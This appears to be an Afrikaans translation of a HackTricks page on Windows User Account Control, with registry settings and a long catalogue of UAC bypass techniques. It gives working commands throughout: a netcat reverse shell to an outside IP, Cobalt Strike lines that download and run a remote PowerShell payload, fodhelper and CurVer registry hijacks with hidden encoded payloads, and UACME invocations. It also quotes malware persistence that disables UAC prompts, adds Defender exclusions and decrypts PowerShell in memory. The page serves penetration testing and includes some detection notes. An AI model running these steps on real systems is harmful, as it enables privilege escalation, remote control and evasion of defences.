# <span class="translation-source-anchor" id="uac---user-account-control"></span>UAC – Gebruikersrekeningbeheer

{{#include ../../banners/hacktricks-training.md}}

## UAC

[Gebruikersrekeningbeheer (UAC)](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/how-user-account-control-works) is ’n kenmerk wat ’n **toestemmingsversoek vir handelinge met verhoogde regte** moontlik maak. Toepassings het verskillende `integrity`vlakke, en ’n program met ’n **hoë vlak** kan take uitvoer wat **die stelsel moontlik in gevaar kan stel**. Wanneer UAC geaktiveer is, **loop toepassings en take altyd onder die sekuriteitskonteks van ’n nie-administrateurrekening** , tensy ’n administrateur hierdie toepassings/take uitdruklik magtig om met administrateurvlaktoegang tot die stelsel te loop. Dit is ’n geriefsfunksie wat administrateurs teen onbedoelde veranderinge beskerm, maar word nie as ’n sekuriteitsgrens beskou nie.<sup>[[2]](#references)</sup>

Vir meer inligting oor integriteitsvlakke:


{{#ref}}
../windows-local-privilege-escalation/integrity-levels.md
{{#endref}}

Wanneer UAC in plek is, kry ’n administrateurgebruiker 2 tokens: ’n standaardgebruikertoken om gewone handelinge op medium integriteit uit te voer, en een met die administrateurvoorregte.

Hierdie [bladsy](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/how-user-account-control-works) bespreek breedvoerig hoe UAC werk en sluit die aanmeldproses en gebruikerservaring in, sowel as UAC-argitektuur.<sup>[[2]](#references)</sup> Administrateurs kan sekuriteitsbeleide gebruik om te bepaal hoe UAC op plaaslike vlak vir hul organisasie werk (met secpol.msc), of dit in ’n Active Directory-domeinomgewing op te stel en deur middel van Groepbeleidsobjekte (GPO’s) uit te stuur. Die verskillende instellings word [hier](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings) in besonderhede bespreek. Daar is 10 Groepbeleidinstellings wat vir UAC gestel kan word. Die volgende tabel verskaf verdere besonderhede:

| Groepbeleidinstelling                                                                                                                                                                                                                                                                                                                                                           | Registersleutel                | Verstekinstelling                                              |
| ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ | --------------------------- | ------------------------------------------------------------ |
| [Gebruikersrekeningbeheer: Admin-goedkeuringsmodus vir die ingeboude Administrateurrekening](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-admin-approval-mode-for-the-built-in-administrator-account)                                                                                                           | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\FilterAdministratorToken`   | `0` (Gedeaktiveer)                                             |
| [Gebruikersrekeningbeheer: Gedrag van die versoek om verhoogde regte vir administrateurs in Admin-goedkeuringsmodus](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-behavior-of-the-elevation-prompt-for-administrators-in-admin-approval-mode)                                                                     | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\ConsentPromptBehaviorAdmin` | `5` (Vra om toestemming vir nie-Windows-binêre lêers op die veilige werkskerm) |
| [Gebruikersrekeningbeheer: Gedrag van die versoek om verhoogde regte vir standaardgebruikers](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-behavior-of-the-elevation-prompt-for-standard-users)                                                                                                             | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\ConsentPromptBehaviorUser`  | `1` (Vra vir aanmeldbewyse op die veilige werkskerm)         |
| [Gebruikersrekeningbeheer: Bespeur toepassingsinstallasies en vra vir verhoogde regte](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-detect-application-installations-and-prompt-for-elevation)                                                                                                 | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableInstallerDetection`   | `1` (Geaktiveer; by verstek gedeaktiveer in Enterprise)           |
| [Gebruikersrekeningbeheer: Verhoog slegs die bevoegdheidsvlak van uitvoerbare lêers wat onderteken en bekragtig is](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-only-elevate-executables-that-are-signed-and-validated)                                                             | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\ValidateAdminCodeSignatures` | `0` (Gedeaktiveer)                                             |
| [Gebruikersrekeningbeheer: Verhoog slegs die bevoegdheidsvlak van UIAccess-toepassings wat op veilige liggings geïnstalleer is](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-only-elevate-uiaccess-applications-that-are-installed-in-secure-locations)                                                             | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableSecureUIAPaths`       | `1` (Geaktiveer)                                              |
| [Gebruikersrekeningbeheer: Laat alle administrateurs in Admin-goedkeuringsmodus loop](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-run-all-administrators-in-admin-approval-mode)                                                                                                                            | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableLUA`                  | `1` (Geaktiveer)                                              |
| [Gebruikersrekeningbeheer: Laat UIAccess-toepassings toe om vir verhoogde bevoegdhede te vra sonder om die veilige werkskerm te gebruik](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-allow-uiaccess-applications-to-prompt-for-elevation-without-using-the-secure-desktop)                                   | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableUIADesktopToggle`     | `0` (Gedeaktiveer)                                             |
| [Gebruikersrekeningbeheer: Skakel oor na die veilige werkskerm wanneer daar vir verhoogde bevoegdhede gevra word](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-switch-to-the-secure-desktop-when-prompting-for-elevation)                                                                               | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\PromptOnSecureDesktop`      | `1` (Geaktiveer)                                              |
| [Gebruikersrekeningbeheer: Virtualiseer mislukte lêer- en registerskryfbewerkings na liggings per gebruiker](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-virtualize-file-and-registry-write-failures-to-per-user-locations)                                                                     | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableVirtualization`       | `1` (Geaktiveer)                                              |

### <span class="translation-source-anchor" id="policies-for-installing-software-on-windows"></span>Beleide vir die installering van sagteware op Windows

Die **plaaslike sekuriteitsbeleide** ("secpol.msc" op die meeste stelsels) is by verstek so opgestel dat dit **nie-admingebruikers verhoed om sagteware te installeer**. Dit beteken dat selfs al kan ’n nie-admingebruiker die installeerder vir jou sagteware aflaai, hulle dit nie sonder ’n adminrekening sal kan laat loop nie.

### <span class="translation-source-anchor" id="registry-keys-to-force-uac-to-ask-for-elevation"></span>Registersleutels om UAC te dwing om vir verhoogde bevoegdhede te vra

As ’n standaardgebruiker sonder adminregte kan jy verseker dat UAC die **standaardrekening vir aanmeldbewyse vra** wanneer dit sekere aksies probeer uitvoer. Hierdie aksie vereis dat sekere **registersleutels** gewysig word, waarvoor jy adminregte nodig het, tensy daar ’n **UAC-omseiling** is, of die aanvaller reeds as admin aangemeld is.

Selfs al is die gebruiker in die **Administrateurs** -groep, dwing hierdie veranderinge die gebruiker om **hul rekeningbewyse weer in te voer** om administratiewe aksies uit te voer.

**In die praktyk is dit slegs nuttig wanneer jy reeds ’n verhoogde token, ’n UAC-omseiling of ’n verkeerde opstelling het wat jou toelaat om hierdie sleutels te verander; anders word die registers­kryfbewerking self geblokkeer.**

Die volgende register­sleutels en -inskrywings moet verander word (met hul verstekwaardes tussen hakies):

- `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System`:
  - `ConsentPromptBehaviorUser` = 1 (3)
  - `ConsentPromptBehaviorAdmin` = 1 (5)
  - `PromptOnSecureDesktop` = 1 (1)

Dit kan ook met die hand via die Plaaslike Sekuriteitsbeleid-nutsding gedoen word. Sodra dit verander is, vra administratiewe bewerkings die gebruiker om hul aanmeldbewyse weer in te voer.

### <span class="translation-source-anchor" id="note"></span>Let wel

**Gebruikersrekeningbeheer is nie ’n sekuriteitsgrens nie.** Daarom kan standaardgebruikers nie uit hul rekeninge ontsnap en administrateurregte verkry sonder ’n plaaslike uitbuiting vir die verhoging van voorregte nie.

### <span class="translation-source-anchor" id="ask-for-full-computer-access-to-a-user"></span>Vra ’n gebruiker vir ‘volle toegang tot die rekenaar’

```powershell
hostname | Set-Clipboard
Enable-PSRemoting -SkipNetworkProfileCheck -Force

cd C:\Users\hacedorderanas\Desktop
New-PSSession -Name "Case ID: 1527846" -ComputerName hostname
Enter-PSSession -ComputerName hostname
```

### <span class="translation-source-anchor" id="uac-privileges"></span>UAC-regte

- Internet Explorer se beskermde modus gebruik integriteitskontroles om te voorkom dat prosesse met ’n hoë integriteitsvlak (soos webblaaiers) toegang kry tot data met ’n lae integriteitsvlak (soos die gids vir tydelike internetlêers). Dit word gedoen deur die blaaier met ’n lae-integriteitstoken te laat loop. Wanneer die blaaier probeer om toegang te kry tot data wat in die lae-integriteitsone gestoor is, kontroleer die bedryfstelsel die proses se integriteitsvlak en verleen toegang dienooreenkomstig. Hierdie kenmerk help voorkom dat aanvalle met afstandkode-uitvoering toegang tot sensitiewe data op die stelsel verkry.
- Wanneer ’n gebruiker by Windows aanmeld, skep die stelsel ’n toegangstoken wat ’n lys van die gebruiker se regte bevat. Regte word gedefinieer as die kombinasie van ’n gebruiker se bevoegdhede en vermoëns. Die token bevat ook ’n lys van die gebruiker se aanmeldbewyse, wat gebruik word om die gebruiker by die rekenaar en by hulpbronne op die netwerk te verifieer.

### <span class="translation-source-anchor" id="autoadminlogon"></span>Outomatiese aanmelding

Om Windows so in te stel dat ’n spesifieke gebruiker outomaties by die opstart aanmeld, stel die **`AutoAdminLogon`-registersleutel** in. Dit is nuttig vir kiosk-omgewings of vir toetsdoeleindes. Gebruik dit slegs op veilige stelsels, aangesien dit die wagwoord in die register blootstel.

Stel die volgende sleutels in met die Registerredigeerder of `reg add`:

- `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon`:
  - `AutoAdminLogon` = 1
  - `DefaultUsername` = gebruikersnaam
  - `DefaultPassword` = wagwoord

Om na normale aanmeldgedrag terug te keer, stel `AutoAdminLogon` op 0.

## <span class="translation-source-anchor" id="uac-bypass"></span>UAC-omseiling

> [!TIP]
> Let daarop dat as jy grafiese toegang tot die slagoffer het, UAC-omseiling eenvoudig is, aangesien jy bloot op "Ja" kan klik wanneer die UAC-aanpor verskyn

UAC-omseiling is nodig in die volgende situasie: **UAC is geaktiveer, jou proses loop in ’n konteks met medium integriteit, en jou gebruiker behoort aan die administrateursgroep**.

Dit is belangrik om te noem dat dit **baie moeiliker is om UAC te omseil wanneer dit op die hoogste sekuriteitsvlak (Altyd) is as op enige van die ander vlakke (Verstek).**

### <span class="translation-source-anchor" id="fast-triage-from-a-medium-integrity-shell"></span>Vinnige triage vanaf ’n medium-integriteitsdop

Voordat jy ’n omseiling probeer, bevestig dat jy in die regte scenario is en koppel die gasheerbouweergawe aan bekende werkende metodes:

```powershell
whoami /groups
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v EnableLUA
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v ConsentPromptBehaviorAdmin
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v PromptOnSecureDesktop
powershell -c "Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion' | select ProductName,DisplayVersion,CurrentBuild,UBR"
schtasks /Query /TN "\Microsoft\Windows\DiskCleanup\SilentCleanup"
```

Praktiese notas:
- As `EnableLUA=0`, het jy nie ’n omseiling nodig nie: enige admin-token kan hoë integriteit direk aanvra.
- `ConsentPromptBehaviorAdmin=2` of `5` is die algemene scenario vir outomatiese verhoging/COM-gebaseerde omseilings.
- `Always Notify` verhoog die drempel, maar jy moet steeds die presiese bouweergawe toets eerder as om mislukking te aanvaar: UACME hou steeds rekord van sommige metodes wat met `AlwaysNotify compatible` versoenbaar is op moderne Windows-bouweergawes.<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="uac-disabled"></span>UAC gedeaktiveer

As UAC reeds gedeaktiveer is (`ConsentPromptBehaviorAdmin` is **`0`**), kan jy **'n omgekeerde dop met administrateurvoorregte uitvoer** (hoë integriteitsvlak) met iets soos:

```bash
#Put your reverse shell instead of "calc.exe"
Start-Process powershell -Verb runAs "calc.exe"
Start-Process powershell -Verb runAs "C:\Windows\Temp\nc.exe -e powershell 10.10.14.7 4444"
```

#### <span class="translation-source-anchor" id="uac-bypass-with-token-duplication"></span>UAC-omseiling met token-duplisering

- [https://ijustwannared.team/2017/11/05/uac-bypass-with-token-duplication/](https://ijustwannared.team/2017/11/05/uac-bypass-with-token-duplication/)
- [https://www.tiraniddo.dev/2018/10/farewell-to-token-stealing-uac-bypass.html](https://www.tiraniddo.dev/2018/10/farewell-to-token-stealing-uac-bypass.html)

### <span class="translation-source-anchor" id="local-rpc--reusable-debug-object"></span>Plaaslike RPC + herbruikbare ontfoutingsobjek

Die plaaslike AppInfo-RPC-koppelvlak `201ef99a-7fa0-444c-9399-19ba84f12a1a` kan ’n proses skep met ontfouting geaktiveer. Prosesse wat via ontfouting op dieselfde draad geskep word, deel die draad se ontfoutingsobjek; ’n skeppingsontfoutingsgebeurtenis bevat ’n prosesgreep met volle toegang, selfs wanneer die RPC-resultaat self slegs beperkte toegang verleen. Dit maak die hergebruik van ontfoutingsobjekte ’n UAC-primitief vir ’n gebruiker met medium-integriteit wat lid van die Administrators-groep is.<sup>[[11]](#references)[[12]](#references)</sup>

’n Praktiese ketting verloop so:<sup>[[11]](#references)[[12]](#references)</sup>

1. Roep die plaaslike RPC-metode aan (direk of via `NdrAsyncClientCall`) om ’n nie-verhoogde opofferingsproses met ontfouting geaktiveer te skep.
2. Vra `ProcessDebugObjectHandle` met `NtQueryInformationProcess` aan, ontkoppel dit met `NtRemoveProcessDebug`, behou die objek en beëindig die opofferingsproses.
3. Gebruik dieselfde RPC-koppelvlak om ’n vertroude proses met outomatiese verhoging te skep, en koppel dan die gestoorde objek aan die aanroepende draad deur `DbgUiSetThreadDebugObject`.
4. Roep `WaitForDebugEvent` aan en neem die prosesgreep uit die `CREATE_PROCESS_DEBUG_EVENT`; dupliseer dit met `NtDuplicateObject` voordat jy voortgaan.
5. Verskaf die gedupliseerde greep aan `UpdateProcThreadAttribute(PROC_THREAD_ATTRIBUTE_PARENT_PROCESS, ...)` en begin die loonvrag met ’n uitgebreide opstartinligtingstruktuur. Dit hergebruik die verhoogde proseskonteks en gee die kindproses ook ’n ouer-kind-verhouding wat vertroud lyk.

Soek na die kort volgorde, nie net na die binêre lêer met outomatiese verhoging nie: plaaslike AppInfo-RPC-prosesskepping, navrae vir `ProcessDebugObjectHandle`, ontkoppeling/herkoppeling van die ontfouter, ’n onmiddellike skeppingsontfoutingsgebeurtenis, duplisering van handvatsels, en ’n kindproses waarvan die aangetekende ouer nie ooreenstem met die proses wat die skeppings-API’s uitgevoer het nie.<sup>[[12]](#references)</sup>

### <span class="translation-source-anchor" id="very-basic-uac-bypass-full-file-system-access"></span>**Baie** basiese UAC-“omseiling” (volle toegang tot die lêerstelsel)

As jy ’n dop het met ’n gebruiker wat lid is van die Administrators-groep, kan jy die **C$-deel** via SMB (lêerstelsel) plaaslik op ’n nuwe skyf koppel en sal jy **toegang hê tot alles in die lêerstelsel** (selfs die Administrateur se tuisvouer).

> [!WARNING]
> **Dit lyk of hierdie truuk nie meer werk nie**

```bash
net use Z: \\127.0.0.1\c$
cd C$

#Or you could just access it:
dir \\127.0.0.1\c$\Users\Administrator\Desktop
```

### <span class="translation-source-anchor" id="uac-bypass-with-cobalt-strike"></span>UAC-omseiling met Cobalt Strike

Die Cobalt Strike-tegnieke werk slegs as UAC nie op sy maksimum sekuriteitsvlak ingestel is nie

```bash
# UAC bypass via token duplication
elevate uac-token-duplication [listener_name]
# UAC bypass via service
elevate svc-exe [listener_name]

# Bypass UAC with Token Duplication
runasadmin uac-token-duplication powershell.exe -nop -w hidden -c "IEX ((new-object net.webclient).downloadstring('http://10.10.5.120:80/b'))"
# Bypass UAC with CMSTPLUA COM interface
runasadmin uac-cmstplua powershell.exe -nop -w hidden -c "IEX ((new-object net.webclient).downloadstring('http://10.10.5.120:80/b'))"
```

**Empire** en **Metasploit** het ook verskeie modules om **die** **UAC te omseil**.

### <span class="translation-source-anchor" id="elevated-com-interfaces-icmluautil--cmstplua"></span>Verhoogde COM-koppelvlakke (`ICMLuaUtil` / `CMSTPLUA`)

COM-objekte met outomatiese verhoging bly ’n praktiese UAC-aanvalsoppervlak in moderne weergawes. UACME hou steeds `ICMLuaUtil` dop as werkend op huidige Windows-takke, en aanvalsgereedskap pas `CMSTPLUA` steeds aan deur ’n interaktiewe werkskermproses te kombineer, 64-bis-uitvoering, en soms PEB-/prosesnabootsing voordat die COM Elevation Moniker aangeroep word.<sup>[[3]](#references)</sup>

Praktiese wenke:
- Verkies ’n **64-bis** -proses in die gebruiker se **interaktiewe sessie** (gewoonlik `explorer.exe` of ’n kindproses daarvan).
- As ’n rou dop misluk, probeer weer met ’n BOF-/UACME-implementering eerder as ’n naïewe `CreateProcess`-omhulsel.
- Verwag dat die kindproses in ’n **afsonderlike proses met verhoogde regte** sal loop; baie BOF’s verhoog nie die huidige beacon se regte in plek nie.

### <span class="translation-source-anchor" id="krbuacbypass"></span>KRBUAC-omseiling

Dokumentasie en nutsding in [https://github.com/wh0amitz/KRBUACBypass](https://github.com/wh0amitz/KRBUACBypass)

### <span class="translation-source-anchor" id="uac-bypass-exploits"></span>UAC-omseilings

[**UACME**](https://github.com/hfiref0x/UACME) is ’n versameling UAC-omseilingstegnieke. Kompileer dit met Visual Studio of MSBuild; die bouproses skep verskeie uitvoerbare lêers (byvoorbeeld `Source\Akagi\output\x64\Debug\Akagi.exe`), dus kies die metode wat geskik is vir die teikenbou.<sup>[[3]](#references)</sup>\
Wees versigtig: sommige omseilings begin sigbare programme of aanporboodskappe wat die gebruiker kan waarsku.<sup>[[3]](#references)</sup>

UACME dui die **bouweergawe aan waarin elke tegniek begin werk het**.<sup>[[3]](#references)</sup> Jy kan na ’n tegniek soek wat op jou weergawes van toepassing is:

```powershell
PS C:\> [environment]::OSVersion.Version

Major  Minor  Build  Revision
-----  -----  -----  --------
10     0      14393  0
```

Met [hierdie](https://en.wikipedia.org/wiki/Windows_10_version_history) bladsy kan jy ook die Windows-vrystelling `1607` uit die bouweergawes aflei.

’n Praktiese werksvloei is om eers die **gasheerbouweergawe te bepaal** en dan eers die ooreenstemmende metode te gebruik:

```cmd
python main.py --scan uac
Akagi64.exe 33 C:\Windows\System32\cmd.exe
```

- `WinPwnage` vergelyk vinnig die plaaslike bouweergawe met sy bekende UAC-metodes, wat handig is om vinnig onwerkende PoC’s uit te skakel.<sup>[[4]](#references)</sup>
- `UACME` bly die beste openbare katalogus om ’n omseiling aan ’n presiese bouweergawe te koppel. Weergawe 3.7.1 het metodes 83–85 bygevoeg, terwyl die vorige vrystelling bestaande metodes weer teen **Windows 11 25H2** getoets het; kyk weer na die metodetabel en vrystellingnotas eerder as om te aanvaar dat ’n ou PoC steeds onveranderd van toepassing is.<sup>[[3]](#references)[[9]](#references)</sup>

### <span class="translation-source-anchor" id="always-notify-capable-wnfuiaccess-chains-uacme-371"></span>WNF-/UIAccess-kettings wat met Always Notify werk (UACME 3.7.1)

`Always Notify` skakel nie elke UAC-omseiling uit nie. UACME 3.7.1 implementeer drie nuwe x64-metodes wat gebruikerbeheerbare omgewings-/protokoltoestand met gedrag van verhoogde geskeduleerde take of UIAccess kombineer, en merk almal as `AlwaysNotify compatible`:<sup>[[3]](#references)[[9]](#references)</sup>

- **83 — UnifiedConsent:** herlei `SystemRoot` sodat die WNF-geaktiveerde `\Microsoft\Windows\ConsentUX\UnifiedConsent\UnifiedConsentSyncTask` verhoogde `taskhostw.exe` laat sylaai `unifiedconsent.dll`. UACME volg dit vanaf Windows 10-bouweergawe 19041.
- **84 — TabTip:** gebruik dieselfde omgewingsveranderlike-primitief teen UIAccess `TabTip.exe`, wat, afhangend van die bouweergawe, `windows.storage.dll`, `ApplicationTargetedFeatureDatabase.dll` of `rsaenh.dll` laai; maak dan ’n oorgang vanuit die gevolglike UIAccess-konteks met hoë integriteit. UACME volg dit vanaf Windows 8.1 / Server 2016.
- **85 — Narrator:** kaap die per-gebruiker-protokol `feedback-hub`, beheer Narrator met `Alt+CapsLock+F`, en begin dan ’n skryfbare kopie van `osk.exe` wat `OskSupport.dll` sylaai. Dit vereis ’n interaktiewe werkskerm en word vanaf Windows 10 1809 / Server 2019 gevolg.

Nadat jy die loonvrageenhede en Akagi gebou het soos deur UACME gedokumenteer, roep die ooreenstemmende metodennommer aan (die opsionele opdrag is by verstek `cmd.exe`):

```cmd
Akagi64.exe 83 C:\Windows\System32\cmd.exe
Akagi64.exe 84 C:\Windows\System32\cmd.exe
Akagi64.exe 85 C:\Windows\System32\cmd.exe
```

Metodes 84 en 85 is afhanklik van UIAccess-/werkskerminteraksie, dus moenie verwag dat hulle onveranderd vanuit Sessie 0 of ’n nie-interaktiewe diensdop sal werk nie. Al drie manipuleer omgewings-/protokoltoestand en plaas DLL’s; ondersoek die implementering en verwyder dié artefakte ná toetsing.<sup>[[3]](#references)[[9]](#references)</sup>

### <span class="translation-source-anchor" id="quick-assist-webview2-loader-override-always-notify"></span>Quick Assist WebView2-laaier-oorheersing (Stel altyd in kennis)

Op klassieke UAC kan die ondertekende UIAccess `QuickAssist.exe` begin sonder ’n toestemmingsboodskap, selfs by **Stel altyd in kennis**. Die WebView2-laaier aanvaar die per-gebruiker `HKCU\Software\Policies\Microsoft\Edge\WebView2\BrowserExecutableFolder`-oorheersing, met ’n `QuickAssist.exe`-stringwaarde wat na die gekose vouer wys. As daardie vouer ’n aanvaller-DLL by `EBWebView\x64\EmbeddedBrowserWebView.dll` bevat (of `x86` vir ’n 32-bis-bou), laai die DLL binne die UIAccess-proses met hoë integriteit. Dit is **nog nie ’n administrateurtoken nie**: om administrateurvoorregte te verkry, beweeg oor na ’n bestaande proses met hoë integriteit en ’n venster op dieselfde werkskerm, of begin ’n toeganklike verhoogde taak wat een skep, met die [UIAccess-werkvloei vir vensterhake/prosesgreep](../windows-local-privilege-escalation/uiaccess-admin-protection-bypass.md#why-uiaccess-enables-an-admin-protection-escape).<sup>[[17]](#references)[[18]](#references)[[19]](#references)</sup>

Die oorspronklike PoC bondel die WebView2-DLL en weergawehulpbron, skryf die tydelike oorheersing, begin `ms-quick-assist:` en verwyder daarna sy artefakte. Bou die PoC en sy voorbeeld-DLL, en toets dan vanuit ’n interaktiewe kliëntsessie met Quick Assist en WebView2 geïnstalleer; metode **81** in UACME is nog ’n implementering. Moenie aanvaar dat dit op huidige **Administrator Protection** -bouweergawes werk nie: Microsoft het UIAccess-beginsels verander om ’n gefiltreerde skadu-administrateurtoken te gebruik, waardeur die vereiste vir ’n gedeelde gebruikersprofiel vir hierdie laaier-oorheersing verval.<sup>[[17]](#references)[[3]](#references)[[19]](#references)</sup>

```cmd
QuickAssist_UAC_Bypass.exe OskSupport.dll
```

### <span class="translation-source-anchor" id="uac-bypass--fodhelperexe-registry-hijack"></span>UAC-omseiling – fodhelper.exe (registerykaping)

Die vertroude binêre `fodhelper.exe` word op moderne Windows outomaties verhoog. Wanneer dit geloods word, raadpleeg dit die onderstaande registerpad per gebruiker sonder om die `DelegateExecute`-werkwoord te valideer. Deur ’n opdrag daar te plaas, kan ’n proses met Medium-integriteit (waar die gebruiker ’n lid van Administrators is) ’n proses met Hoë-integriteit begin sonder ’n UAC-aanvraag.

Registerpad wat fodhelper raadpleeg:
```text
HKCU\Software\Classes\ms-settings\Shell\Open\command
```

<details>
<summary>PowerShell-stappe (stel jou loonvrag in en aktiveer dit dan)</summary>

```powershell
# Optional: from a 32-bit shell on 64-bit Windows, spawn a 64-bit PowerShell for stability
C:\\Windows\\sysnative\\WindowsPowerShell\\v1.0\\powershell -nop -w hidden -c "$PSVersionTable.PSEdition"

# 1) Create the vulnerable key and values
New-Item -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Force | Out-Null
New-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "DelegateExecute" -Value "" -Force | Out-Null

# 2) Set default command to your payload (example: reverse shell or cmd)
# Replace <BASE64_PS> with your base64-encoded PowerShell (or any command)
Set-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "(default)" -Value "powershell -ExecutionPolicy Bypass -WindowStyle Hidden -e <BASE64_PS>" -Force

# 3) Trigger auto-elevation
Start-Process -FilePath "C:\\Windows\\System32\\fodhelper.exe"

# 4) (Recommended) Cleanup
Remove-Item -Path "HKCU:\Software\Classes\ms-settings\Shell\Open" -Recurse -Force
```

</details>
Notes:
- Werk wanneer die huidige gebruiker ’n lid van Administrators is en die UAC-vlak verstek/soepel is (nie Altyd in kennis stel met bykomende beperkings nie).
- Gebruik die `sysnative`-pad om ’n 64-bis PowerShell vanaf ’n 32-bis-proses op 64-bis Windows te begin.
- Die loonvrag kan enige opdrag wees (PowerShell, cmd of ’n EXE-pad). Vermy aanpor-koppelvlakke vir sluipbedrywighede.

#### <span class="translation-source-anchor" id="computerdefaultsexe-trigger-for-the-same-ms-settings-handler"></span>`ComputerDefaults.exe`-aktiveerder vir dieselfde `ms-settings`-hanteerder

`ComputerDefaults.exe` los dieselfde `fodhelper.exe`-assosiasie per gebruiker vir `ms-settings\Shell\Open\command` op.<sup>[[13]](#references)[[14]](#references)</sup> Nadat die verstekopdrag en leë `DelegateExecute`-waarde hierbo gestel is, gebruik `Start-Process "$env:WINDIR\System32\ComputerDefaults.exe"` as ’n alternatiewe aktiveerder; moenie die registeropstelling herhaal nie.<sup>[[13]](#references)[[14]](#references)</sup> Die voorvereistes van die administrateur met Medium-integriteit en die UAC-beleid in die `fodhelper.exe`-aantekeninge hierbo geld steeds.<sup>[[2]](#references)[[3]](#references)</sup> UACME lys hierdie aktiveerder vanaf Windows 10 RS4 (bou 17134), dus moet dit op die teikenbou nagegaan word.<sup>[[3]](#references)</sup>

#### <span class="translation-source-anchor" id="curverextension-hijack-variant-hkcu-only"></span>CurVer-/uitbreidingkaperingsvariant (slegs HKCU)

Onlangse voorbeelde wat `fodhelper.exe` misbruik, vermy `DelegateExecute` en **herlei eerder die `ms-settings`-ProgID** via die `CurVer`-waarde per gebruiker. Die outomaties verhoogde binêre los steeds die hanteerder onder `HKCU` op, dus is geen administrasietoken nodig om die sleutels te plaas nie:<sup>[[5]](#references)</sup>

```powershell
# Point ms-settings to a custom extension (.thm) and map that extension to our payload
New-Item -Path "HKCU:\Software\Classes\.thm\Shell\Open" -Force | Out-Null
New-ItemProperty -Path "HKCU:\Software\Classes\.thm\Shell\Open\command" -Name "(default)" -Value "C:\\ProgramData\\rKXujm.exe" -Force | Out-Null
Set-ItemProperty -Path "HKCU:\Software\Classes\ms-settings" -Name "CurVer" -Value ".thm" -Force

Start-Process "C:\\Windows\\System32\\fodhelper.exe"   # auto-elevates and runs rKXujm.exe
```

Sodra dit verhoog is, **deaktiveer** wanware gewoonlik toekomstige aanporboodskappe deur `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\ConsentPromptBehaviorAdmin` op `0` te stel, waarna dit verdere verdedigingsontduiking uitvoer (bv. `Add-MpPreference -ExclusionPath C:\ProgramData`) en volhardingsmeganismes herskep om met hoë integriteit te loop. ’n Tipiese volhardingstaak stoor ’n **XOR-geënkripteerde PowerShell-skrip** op skyf en dekodeer/voer dit elke uur in die geheue uit:<sup>[[5]](#references)</sup>

```powershell
schtasks /create /sc hourly /tn "OneDrive Startup Task" /rl highest /tr "cmd /c powershell -w hidden $d=[IO.File]::ReadAllBytes('C:\ProgramData\VljE\zVJs.ps1');$k=[Text.Encoding]::UTF8.GetBytes('Q');for($i=0;$i -lt $d.Length;$i++){$d[$i]=$d[$i]-bxor$k[$i%$k.Length]};iex ([Text.Encoding]::UTF8.GetString($d))"
```

Hierdie variant maak steeds die dropper skoon en laat net die opgevoerde loonvragte agter, wat beteken dat opsporing afhanklik is van monitering van die **`CurVer`-kaping**, peuterwerk met `ConsentPromptBehaviorAdmin`, die skep van Defender-uitsluitings, of geskeduleerde take wat PowerShell in die geheue dekripteer.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="uac-bypass-via-silentcleanup-task-hkcuenvironmentwindir"></span>UAC-omseiling via die `SilentCleanup`-taak (`HKCU\Environment\windir`)

`SilentCleanup` begin `cleanmgr.exe` met die hoogste voorregte en brei `%windir%` uit vanaf die gebruiker se omgewing. As jy beheer oor `HKCU\Environment\windir` het, kan jy daardie uitbreiding na ’n arbitrêre opdrag herlei en hoë integriteit verkry sonder ’n toestemmingsdialoog.<sup>[[8]](#references)</sup> Hierdie metode is steeds die moeite werd om op onlangse bouweergawes te toets, want UACME hou die tegniek aktief en onlangse probleemnasporing dui daarop dat Windows 11 24H2 dalk net klein aanpassings aan aanhalingstekens vereis.<sup>[[3]](#references)</sup>

```cmd
